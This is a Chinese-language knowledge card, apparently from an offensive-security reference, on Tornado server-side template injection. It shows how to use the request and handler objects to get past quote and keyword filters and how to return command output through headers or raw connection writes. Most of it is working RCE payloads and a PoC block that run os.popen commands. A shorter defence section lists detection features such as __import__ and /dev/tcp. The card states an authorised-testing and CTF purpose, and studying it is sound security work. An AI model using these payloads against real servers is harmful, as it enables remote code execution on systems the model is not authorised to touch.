---
id: web-python-ssti-tornado-handler-request-bypass-echo
title: Tornado SSTI 字符受限与无回显：用 request/handler 上下文对象从请求参数取 payload，set_header/redirect/connection.write 回显
type: scenario
domain: web
path: web/python/ssti
technique: tornado-ssti-handler-request-params-echo
aliases:
- Tornado handler 对象
- request.method 免引号传参
- handler.get_argument(request.method)
- Tornado 无回显
- connection.write 回显
- handler.set_header 回显
- Tornado SSTI 绕过
tags:
- python
- ssti
- tornado
- blacklist-bypass
- waf-bypass
- no-echo
- handler
- request
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V755
  verified_at: '2026-11-14T12:30:57+08:00'
  notes: 已对照原文核对；PoC 与 Tornado 6.5.2 源码一致（render 上下文含 handler/request；send_error(status_code, **kwargs) 的 reason 进状态行、decode_argument 仅做 utf-8 解码，已修正两处表述）；原文无图无响应截图，未在真实靶场复测回显通道
---

## 一句话结论

Tornado 模板注入时渲染上下文默认带有 `request`（`tornado.httputil.HTTPServerRequest`）与 `handler`（`tornado.web.RequestHandler`）两个对象；当 WAF 过滤引号、关键字或页面不回显时，可以用它们把 payload 拆到请求参数/Cookie/Header 里再在模板中取回，并用 `handler.set_header`、`handler.redirect`、`request.connection.write` 等把命令结果直接写进响应。

## 原理

- **上下文对象**：`RequestHandler.render`/`render_string` 会在模板命名空间中放入 `request` 与 `handler`（`application` 可经 `handler.application` 访问），模板表达式可直接调用它们的方法；这比只依赖 `__import__` 更灵活。
- **取参原语（绕过引号/关键字过滤）**：
  - `handler.get_argument(name)`、`handler.get_query_argument(name)` 从 GET/POST 取单个值；`request.query_arguments`/`request.body_arguments`/`request.arguments` 返回列表/字典；`request.query`、`request.body`、`request.cookies`、`request.headers`、`request.uri`、`request.full_url` 都是可用的 payload/数据来源。
  - **免引号取参**：`{{eval(handler.get_argument(request.method))}}` 用 `request.method`（值为 `GET`/`POST`）作为参数名，攻击者只需发送 `?GET=__import__("os").popen("id").read()`；模板里没有任何字符串字面量，绕过引号过滤。
  - 字面量转义：模板表达式按 Python 源码编译，字符串中的 `\u0066` 等转义在编译期求值（原文 `{{handler.decode_argument('\u0066')}}` 返回 `f`，实际是字面量 `'\u0066'` 在生成代码里先编译成 `'f'`，decode_argument 本身只做 utf-8 解码），可用于在黑名单下拼字符。
- **回显通道（页面不返回模板输出时）**：
  - `handler.set_header("X", value)` 设置响应头；
  - `handler.redirect(location)` 把结果放进 `Location` 头；
  - `request.connection.write(data)` 直接向底层 HTTP 连接写原始字节（需要自带状态行/头），`request.connection.stream.write`、`request.server_connection.stream.write` 同理；
  - `handler.send_error(status_code, reason=value)` 把 value 写进错误响应的状态行（reason phrase）；更完整的错误页信息需重写 `write_error`。
- **边界**：Tornado 模板没有 Jinja2 那样的过滤器，属性访问仍需要 `.` 或 `[]`（Python 语法），所以该技巧主要解决引号/关键字过滤与无回显，而不是点号过滤；若同时禁点号，需要借助其他取值链或参数传递。

## 触发条件

- 用户输入被当作 Tornado 模板源码渲染（`render_string(user_input)`、写文件后 `render` 等）。
- 渲染上下文包含默认的 `request`/`handler`（Tornado `render` 默认包含）。
- WAF/黑名单过滤引号、命令关键字等，或模板输出不回显。
- 授权测试范围。

## 利用步骤

1. 确认 SSTI：`{{1+1}}` 返回 2、`{{7*7}}` 返回 49；结合报错栈确认 Tornado。
2. 验证上下文对象：`{{request.method}}`、`{{handler.settings}}`、`{{handler.request.host}}`。
3. 免引号传 payload：模板放 `{{eval(handler.get_argument(request.method))}}`，请求发送 `?GET=__import__("os").popen("id").read()`（POST 时参数名为 `POST`）。
4. 若关键字被过滤：把完整命令放进另一个参数（如 `cmd`），模板只写 `{{eval(handler.get_argument("cmd"))}}`；或用 `\uNNNN` 字面量转义拼字符（由生成的 Python 代码在编译期求值）。
5. 若无回显：改用 `{{handler.set_header("X-Cmd", __import__("os").popen("id").read())}}` 或 `{% raw request.connection.write(("HTTP/1.1 200 OK\r\nCMD: "+__import__("os").popen("id").read()).encode()+b"hacked: ")%}`，从响应头/原始响应读取结果。
6. 需要读取配置（如 cookie_secret）时用 `{{handler.settings}}`/`{{handler.application.settings}}`。

## PoC

```text
# 免引号：参数名用 HTTP 方法
{{eval(handler.get_argument(request.method))}}
GET /?GET=__import__("os").popen("id").read() HTTP/1.1

# 关键字过滤：payload 放独立参数
{{eval(handler.get_argument("cmd"))}}
GET /?cmd=__import__("os").popen("id").read()

# 无回显：写响应头
{{handler.set_header("X-Cmd", __import__("os").popen("id").read())}}

# 无回显：直接写连接（原始 HTTP 响应）
{% raw request.connection.write(("HTTP/1.1 200 OK\r\nCMD: "+__import__("os").popen("id").read()).encode()+b"hacked: ")%}
```

## 变体与关联

- **取值来源变体**：`request.cookies`、`request.headers`、`request.query_arguments`、`request.body_arguments`、`request.files` 都可承载 payload 或参数；`str(request)`/`request.uri` 切片可在无点号时取到查询串。
- **Tornado 基础注入**：`{% import os %}{{ os.system(...) }}` 见 [[web-python-ssti-tornado-import-os-system-rce]]。
- **无回显通用思路**：中括号链 + 另一个请求参数取 exec 载荷（Jinja2/Pyramid）见 [[web-python-ssti-noecho-dot-banned-request-params-exec-reverse-shell]]；本卡是 Tornado 专属的 request/handler 对象版本。
- **Application 对象**：`handler.application.settings` 泄露配置、`add_rules` 调任意函数等见 [[web-python-ssti-tornado-application-router-arbitrary-call-memshell]]。
- **边界**：`request`/`handler` 不在上下文（独立使用 `tornado.template.Template` 且未传参）时上述方法不可用，退回 `__import__` 等内置链。

## 检测与防御

- **代码层**：禁止用户输入进入模板源码；模板固定预编译，用户数据只作为变量传入并做白名单/类型校验；不要依赖 autoescape（它只防 XSS，不防模板代码）。
- **WAF/检测**：监控模板参数中的 `handler`、`request`、`get_argument`、`connection.write`、`set_header`、`eval(` 等特征；关注参数值里出现 `__import__`、`os.popen`、`/dev/tcp` 等；同一来源的模板探测请求做风控。
- **运行时**：最小权限运行、限制出网与文件读取、记录异常模板渲染；若使用沙箱，选择真正隔离的执行环境而不是模板引擎自带机制。
- **测试侧提醒**：本卡为授权环境/CTF 方法，payload 按目标上下文调整。
